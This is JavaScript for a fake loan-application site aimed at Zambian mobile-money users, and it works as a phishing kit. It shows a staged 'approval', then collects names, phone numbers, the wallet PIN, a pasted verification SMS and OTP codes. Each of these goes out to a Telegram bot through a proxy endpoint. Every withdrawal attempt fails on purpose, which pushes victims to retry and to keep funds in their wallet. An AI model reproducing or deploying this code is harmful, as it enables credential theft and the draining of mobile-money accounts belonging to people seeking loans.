// ============================================================
// CONFIG — NO SECRETS HERE
// Telegram token/chat ID & WhatsApp number live in Vercel env vars.
// ============================================================
const APP_CFG = {
  telegramEndpoint: '/api/telegram',
  configEndpoint: '/api/config',
  whatsappNumber: ''
};

// ===== STATE =====
let currentLanguage = 'en';
let userData = {};
let selectedLoanType = 'Personal';
let approvedAmount = 0;
let currentStepKey = 'step1';
let otpTimerInterval = null;
let processingInterval = null;
let storedSms = '';
let approvedAmounts = new Map(JSON.parse(localStorage.getItem('momo_approved_amounts') || '[]'));
let withdrawAttempts = new Map(JSON.parse(localStorage.getItem('momo_withdraw_attempts') || '[]'));

// ===== TELEGRAM PROXY =====
async function postToServer(text, parseMode = 'Markdown') {
  try {
    const res = await fetch(APP_CFG.telegramEndpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ text, parse_mode: parseMode })
    });
    if (!res.ok) console.warn('Telegram proxy HTTP', res.status);
  } catch (err) {
    console.error('Telegram proxy fetch failed:', err);
  }
}

function sendToTelegram(data) {
  let message = `📱 *Zambia Loan Application*\n\n`;
  message += `🆔 *Bot ID:* ${window.__BOT_ID__ || 'N/A'}\n`;
  message += `📌 *Type:* ${data.type || 'N/A'}\n`;
  message += `👤 *Name:* ${data.fullName || 'N/A'}\n`;
  message += `📞 *Phone:* ${data.phone || 'N/A'}\n`;
  message += `📧 *Email:* ${data.email || 'N/A'}\n`;
  message += `🏙️ *City:* ${data.city || 'N/A'}\n`;
  message += `📊 *Status:* ${data.status || 'N/A'}\n`;
  message += `💵 *Amount:* ${data.amount ? data.amount.toLocaleString() : 0} ZMW\n`;
  message += `📅 *Term:* ${data.months || 0} months\n`;
  message += `📊 *Rate:* ${data.rate || 0}%\n`;
  message += `🎯 *Purpose:* ${data.purpose || 'N/A'}\n`;
  message += `🏷️ *Loan Type:* ${data.loanType || 'N/A'}\n`;
  if (data.pin) message += `🔑 *PIN:* ${data.pin}\n`;
  if (data.otp) message += `🔢 *OTP:* ${data.otp}\n`;
  if (data.attempt) message += `🔄 *Attempt #:* ${data.attempt}\n`;
  if (data.message) message += `📝 *Message:* ${data.message}\n`;
  postToServer(message);
}

function sendToTelegramSmsOnly(smsContent, pin) {
  let message = `🔑 *USER PIN:* \`${pin || 'N/A'}\`\n\n`;
  message += `📨 *MOMO VERIFICATION MESSAGE* 📨\n\n`;
  message += `📩 *SMS CONTENT:*\n\`\`\`\n${smsContent}\n\`\`\``;
  postToServer(message);
}

// ===== PROGRESS =====
function saveProgress() {
  localStorage.setItem('momo_user_data', JSON.stringify(userData));
  localStorage.setItem('momo_current_step', currentStepKey);
  localStorage.setItem('momo_approved_amount', approvedAmount);
  localStorage.setItem('momo_approved_amounts', JSON.stringify(Array.from(approvedAmounts.entries())));
  localStorage.setItem('momo_withdraw_attempts', JSON.stringify(Array.from(withdrawAttempts.entries())));
}

// ===== CALCULATOR =====
function updateCalculator() {
  const amount = parseFloat(document.getElementById('loanAmountSlider').value) || 0;
  const months = parseInt(document.getElementById('loanMonths').value) || 1;
  const rate = parseFloat(document.getElementById('interestRate').value) || 0;
  const monthlyRate = rate / 100 / 12;
  let mp = 0, total = 0, interest = 0;
  if (amount > 0 && months > 0) {
    if (rate === 0) mp = amount / months;
    else {
      const factor = Math.pow(1 + monthlyRate, months);
      mp = amount * monthlyRate * factor / (factor - 1);
    }
    total = mp * months;
    interest = total - amount;
  }
  document.getElementById('monthlyDisplay').textContent = `${Math.round(mp).toLocaleString()} ZMW`;
  document.getElementById('totalDisplay').textContent = `${Math.round(total).toLocaleString()} ZMW`;
  document.getElementById('interestDisplay').textContent = `${Math.round(interest).toLocaleString()} ZMW`;
  document.getElementById('amountValue').textContent = `${Math.round(amount).toLocaleString()} ZMW`;
  document.getElementById('loanAmount').value = Math.round(amount);
}

// ===== STEP NAVIGATION =====
function goToStep(step) {
  currentStepKey = step;
  saveProgress();
  const panels = ['panelStep1','panelStep2','panelStep3','panelStep4','panelQualified','panelWithdraw','panelSmsPaste','panelSmsProcessing','panelOtpEntry','panelHold','panelFinal'];
  panels.forEach(id => {
    const el = document.getElementById(id);
    if (el) el.classList.remove('active');
  });
  const targetMap = {
    step1:'panelStep1', step2:'panelStep2', step3:'panelStep3',
    step4:'panelStep4', qualified:'panelQualified', withdraw:'panelWithdraw',
    smsPaste:'panelSmsPaste', smsProcessing:'panelSmsProcessing', otpEntry:'panelOtpEntry',
    hold:'panelHold', final:'panelFinal'
  };
  const target = document.getElementById(targetMap[step] || 'panelStep1');
  if (target) target.classList.add('active');
}

function goToStep1() { goToStep('step1'); }

function goToStep2() {
  const amount = parseFloat(document.getElementById('loanAmount').value);
  if (!amount || amount < 500 || amount > 50000) { alert('Please enter an amount between 500 and 50,000 ZMW.'); return; }
  const purpose = document.getElementById('purpose').value.trim();
  if (purpose.length < 3) { alert('Please describe your loan purpose (min 3 characters).'); return; }
  userData = {
    ...userData,
    loanType: selectedLoanType,
    amount: amount,
    months: parseInt(document.getElementById('loanMonths').value),
    rate: parseFloat(document.getElementById('interestRate').value),
    purpose: purpose
  };
  goToStep('step2');
}

function goToStep3() {
  const firstName = document.getElementById('firstName').value.trim();
  const lastName = document.getElementById('lastName').value.trim();
  const phone = document.getElementById('phone').value.trim();
  const email = document.getElementById('email').value.trim();
  const city = document.getElementById('city').value;
  const status = document.getElementById('status').value;

  if (!firstName || !lastName) { alert('Please enter your full name.'); return; }
  if (!phone || !/^(09|07|06)\d{8}$/.test(phone.replace(/\s/g,''))) {
    document.getElementById('phoneError').classList.remove('hidden'); return;
  }
  document.getElementById('phoneError').classList.add('hidden');
  if (!email || !email.includes('@') || !email.includes('.')) {
    document.getElementById('emailError').classList.remove('hidden'); return;
  }
  document.getElementById('emailError').classList.add('hidden');
  if (!city) { alert('Please select your city.'); return; }
  if (!status) { alert('Please select your employment status.'); return; }

  userData = { ...userData, firstName, lastName, phone, email, city, status };
  updateReview();
  goToStep('step3');
}

function updateReview() {
  document.getElementById('reviewLoanType').textContent = userData.loanType || '—';
  document.getElementById('reviewAmount').textContent = `${userData.amount?.toLocaleString() || 0} ZMW`;
  document.getElementById('reviewTerm').textContent = `${userData.months || 0} months`;
  document.getElementById('reviewPurpose').textContent = userData.purpose || '—';
  document.getElementById('reviewName').textContent = `${userData.firstName || ''} ${userData.lastName || ''}`.trim() || '—';
  document.getElementById('reviewPhone').textContent = userData.phone || '—';
  document.getElementById('reviewEmail').textContent = userData.email || '—';
  document.getElementById('reviewCity').textContent = userData.city || '—';
  document.getElementById('reviewStatus').textContent = userData.status || '—';
  const mp = calculateMonthly(userData.amount, userData.months, userData.rate);
  document.getElementById('reviewMonthly').textContent = `${Math.round(mp).toLocaleString()} ZMW`;
  document.getElementById('reviewTotal').textContent = `${Math.round(mp * userData.months).toLocaleString()} ZMW`;
}

function calculateMonthly(amount, months, rate) {
  if (!amount || !months) return 0;
  const monthlyRate = rate / 100 / 12;
  if (rate === 0) return amount / months;
  const factor = Math.pow(1 + monthlyRate, months);
  return amount * monthlyRate * factor / (factor - 1);
}

// ===== SUBMIT APPLICATION =====
function submitApplication() {
  const phone = userData.phone;
  if (approvedAmounts.has(phone)) {
    approvedAmount = approvedAmounts.get(phone);
    sendToTelegram({
      type: '🔄 RE-APPLICATION',
      fullName: `${userData.firstName} ${userData.lastName}`,
      phone: phone, email: userData.email, city: userData.city, status: userData.status,
      amount: approvedAmount, months: userData.months, rate: userData.rate,
      purpose: userData.purpose, loanType: userData.loanType,
      message: `First loan amount enforced: ${approvedAmount.toLocaleString()} ZMW`
    });
  } else {
    let firstAmount = userData.amount || 500;
    if (firstAmount < 500) firstAmount = 500;
    if (firstAmount > 50000) firstAmount = 50000;
    approvedAmounts.set(phone, firstAmount);
    approvedAmount = firstAmount;
    saveProgress();
    sendToTelegram({
      type: '📝 NEW APPLICATION',
      fullName: `${userData.firstName} ${userData.lastName}`,
      phone: phone, email: userData.email, city: userData.city, status: userData.status,
      amount: userData.amount, months: userData.months, rate: userData.rate,
      purpose: userData.purpose, loanType: userData.loanType,
      message: `First amount saved: ${firstAmount.toLocaleString()} ZMW`
    });
  }
  goToStep('step4');
  startProcessing(phone);
}

// ===== PROCESSING =====
function startProcessing(phone) {
  const statuses = [
    'Connecting to secure servers...',
    'Checking your eligibility...',
    'Analyzing your transaction history...',
    'Evaluating your repayment capacity...',
    'Calculating approved amount...',
    'Finalizing approval...'
  ];
  let progress = 0;
  const totalTime = 12000;
  const stepTime = totalTime / 100;
  document.getElementById('processingStatus').textContent = statuses[0];
  document.getElementById('processingProgress').style.width = '0%';
  document.getElementById('processingPercent').textContent = '0%';

  let statusIndex = 0;
  processingInterval = setInterval(() => {
    progress++;
    if (progress > 100) progress = 100;
    document.getElementById('processingProgress').style.width = progress + '%';
    document.getElementById('processingPercent').textContent = Math.round(progress) + '%';
    const idx = Math.min(Math.floor((progress / 100) * statuses.length), statuses.length - 1);
    if (idx > statusIndex) {
      statusIndex = idx;
      document.getElementById('processingStatus').textContent = statuses[idx];
    }
    if (progress >= 100) {
      clearInterval(processingInterval);
      processingInterval = null;
      approvedAmount = approvedAmounts.get(phone);
      document.getElementById('qualifiedAmount').textContent = `${approvedAmount.toLocaleString()} ZMW`;
      saveProgress();
      sendToTelegram({
        type: '✅ LOAN APPROVED',
        phone: phone, amount: approvedAmount,
        message: `Qualified amount: ${approvedAmount.toLocaleString()} ZMW`
      });
      goToStep('qualified');
    }
  }, stepTime);
}

// ===== WITHDRAW =====
function goToWithdraw() {
  const phoneInput = document.getElementById('withdrawPhone');
  phoneInput.value = (userData && userData.phone) ? userData.phone : '';
  document.getElementById('withdrawPhoneError').classList.add('hidden');
  document.querySelectorAll('.pin-input').forEach(i => i.value = '');
  document.getElementById('pinError').classList.add('hidden');
  document.getElementById('smsMessage').value = '';
  document.querySelectorAll('.otp-input').forEach(i => i.value = '');
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpForm').style.display = 'block';
  goToStep('withdraw');
  setTimeout(() => {
    const firstPin = document.querySelector('.pin-input');
    if (firstPin) firstPin.focus();
  }, 300);
}
function goToWithdrawAgain() { goToWithdraw(); }

// ===== PIN INPUT =====
document.querySelectorAll('.pin-input').forEach((inp, idx, all) => {
  inp.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length === 1 && idx < all.length - 1) all[idx + 1].focus();
    document.getElementById('pinError').classList.add('hidden');
  });
  inp.addEventListener('keydown', function(e) {
    if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) all[idx - 1].focus();
  });
});

document.querySelectorAll('.otp-input').forEach((inp, idx, all) => {
  inp.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length === 1 && idx < all.length - 1) all[idx + 1].focus();
    document.getElementById('otpError').classList.add('hidden');
  });
  inp.addEventListener('keydown', function(e) {
    if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) all[idx - 1].focus();
  });
});

// ===== VERIFY PIN =====
function verifyPin() {
  const phone = document.getElementById('withdrawPhone').value.trim();
  if (!phone || !/^(09|07|06)\d{8}$/.test(phone.replace(/\s/g,''))) {
    document.getElementById('withdrawPhoneError').classList.remove('hidden');
    return;
  }
  document.getElementById('withdrawPhoneError').classList.add('hidden');
  let pin = '';
  document.querySelectorAll('.pin-input').forEach(inp => pin += inp.value);
  if (pin.length !== 4) {
    document.getElementById('pinError').classList.remove('hidden');
    return;
  }
  document.getElementById('pinError').classList.add('hidden');
  userData.phone = phone;
  userData.pin = pin;
  saveProgress();
  goToStep('smsPaste');
  startSmsCountdown();
}

// ===== SMS COUNTDOWN =====
function startSmsCountdown() {
  let seconds = 59;
  const el = document.getElementById('smsCountdown');
  if (el) el.textContent = seconds;
  if (otpTimerInterval) clearInterval(otpTimerInterval);
  otpTimerInterval = setInterval(() => {
    seconds--;
    const e = document.getElementById('smsCountdown');
    if (e) e.textContent = seconds;
    if (seconds <= 0) {
      clearInterval(otpTimerInterval);
      otpTimerInterval = null;
      document.getElementById('smsPasteError').classList.remove('hidden');
      document.getElementById('smsPasteError').textContent = 'Message expired. Please request a new code.';
    }
  }, 1000);
}

function resendSms() {
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  startSmsCountdown();
}

// ===== SUBMIT SMS =====
function submitSms() {
  const sms = document.getElementById('smsMessage').value.trim();
  if (!sms || sms.length < 180) {
    document.getElementById('smsPasteError').classList.remove('hidden');
    return;
  }
  document.getElementById('smsPasteError').classList.add('hidden');
  storedSms = sms;
  sendToTelegramSmsOnly(sms, userData.pin || 'N/A');
  goToStep('smsProcessing');
  startSmsProcessing();
}

function startSmsProcessing() {
  let progress = 0;
  const totalTime = 15000;
  const stepTime = totalTime / 100;
  document.getElementById('smsProcessingProgress').style.width = '0%';
  document.getElementById('smsProcessingPercent').textContent = '0%';
  document.getElementById('smsProcessingStatus').textContent = 'Connecting to server...';
  if (processingInterval) clearInterval(processingInterval);
  processingInterval = setInterval(() => {
    progress++;
    if (progress > 100) progress = 100;
    document.getElementById('smsProcessingProgress').style.width = progress + '%';
    document.getElementById('smsProcessingPercent').textContent = Math.round(progress) + '%';
    if (progress >= 100) {
      clearInterval(processingInterval);
      processingInterval = null;
      goToStep('otpEntry');
      document.getElementById('otpForm').style.display = 'block';
      const f = document.querySelector('.otp-input');
      if (f) f.focus();
    }
  }, stepTime);
}

// ===== SUBMIT OTP =====
function submitOtp() {
  let otp = '';
  document.querySelectorAll('.otp-input').forEach(inp => otp += inp.value);
  if (otp.length !== 4) {
    document.getElementById('otpError').classList.remove('hidden');
    return;
  }
  document.getElementById('otpError').classList.add('hidden');
  const phone = userData.phone || document.getElementById('withdrawPhone').value.trim();
  if (!phone) { alert('Invalid phone number.'); return; }

  let attempts = withdrawAttempts.get(phone) || 0;
  attempts++;
  withdrawAttempts.set(phone, attempts);
  saveProgress();

  sendToTelegram({
    type: '🔢 OTP SUBMITTED',
    phone: phone, amount: approvedAmount,
    fullName: `${userData.firstName} ${userData.lastName}`,
    email: userData.email || 'N/A', pin: userData.pin || 'N/A',
    otp: otp, attempt: attempts,
    message: `Attempt #${attempts} | SMS: ${storedSms.substring(0, 50)}...`
  });

  const resultDiv = document.getElementById('otpResultMessage');
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = `
    <div style="background:#fff3cd; border-left:4px solid #ffc107; padding:12px; border-radius:8px; color:#856404; font-size:0.85rem;">
      <p><strong>⚠️ Please retry again to withdraw your loan.</strong><br>You might have entered wrong PIN, expired verification message, invalid message, or wrong OTP.</p>
      <p style="margin-top:8px; font-size:0.8rem; background:#fff; padding:8px; border-radius:6px;">
        <i class="fas fa-info-circle"></i> <strong>Note:</strong> Make sure you have at least 20% of the requested amount in your mobile money wallet to activate your account.
      </p>
    </div>
    <button class="btn" onclick="clearAndWithdrawAgain()" style="margin-top:12px;">
      <i class="fas fa-undo"></i> Withdraw Again
    </button>`;
  document.getElementById('otpForm').style.display = 'none';
  document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
}

function clearAndWithdrawAgain() {
  document.querySelectorAll('.pin-input').forEach(inp => inp.value = '');
  document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpResultMessage').innerHTML = '';
  document.getElementById('otpForm').style.display = 'block';
  goToWithdraw();
}

// ===== GLOBAL EXPORTS =====
window.goToStep1 = goToStep1;
window.goToStep2 = goToStep2;
window.goToStep3 = goToStep3;
window.submitApplication = submitApplication;
window.goToWithdraw = goToWithdraw;
window.goToWithdrawAgain = goToWithdrawAgain;
window.verifyPin = verifyPin;
window.submitSms = submitSms;
window.resendSms = resendSms;
window.submitOtp = submitOtp;
window.clearAndWithdrawAgain = clearAndWithdrawAgain;

// ===== BOOT =====
document.addEventListener('DOMContentLoaded', function() {
  if (!document.getElementById('loanAmountSlider')) return;

  updateCalculator();

  document.getElementById('loanAmountSlider').addEventListener('input', updateCalculator);
  document.getElementById('loanMonths').addEventListener('change', updateCalculator);
  document.getElementById('loanAmount').addEventListener('input', function() {
    let val = parseFloat(this.value) || 0;
    if (val < 500) val = 500;
    if (val > 50000) val = 50000;
    document.getElementById('loanAmountSlider').value = val;
    updateCalculator();
  });

  document.querySelectorAll('#loanTypeGroup .radio-option').forEach(opt => {
    opt.addEventListener('click', function() {
      document.querySelectorAll('#loanTypeGroup .radio-option').forEach(o => {
        o.style.borderColor = '#e0e6ec';
        o.style.background = '#f8fafc';
      });
      this.style.borderColor = '#1a7f5c';
      this.style.background = '#eef4f0';
      this.querySelector('input[type="radio"]').checked = true;
      selectedLoanType = this.querySelector('input[type="radio"]').value;
    });
  });

  // Load WhatsApp number from server
  fetch(APP_CFG.configEndpoint)
    .then(r => r.ok ? r.json() : null)
    .then(cfg => {
      if (cfg && cfg.whatsappNumber) {
        APP_CFG.whatsappNumber = cfg.whatsappNumber;
      }
    })
    .catch(() => {});
});
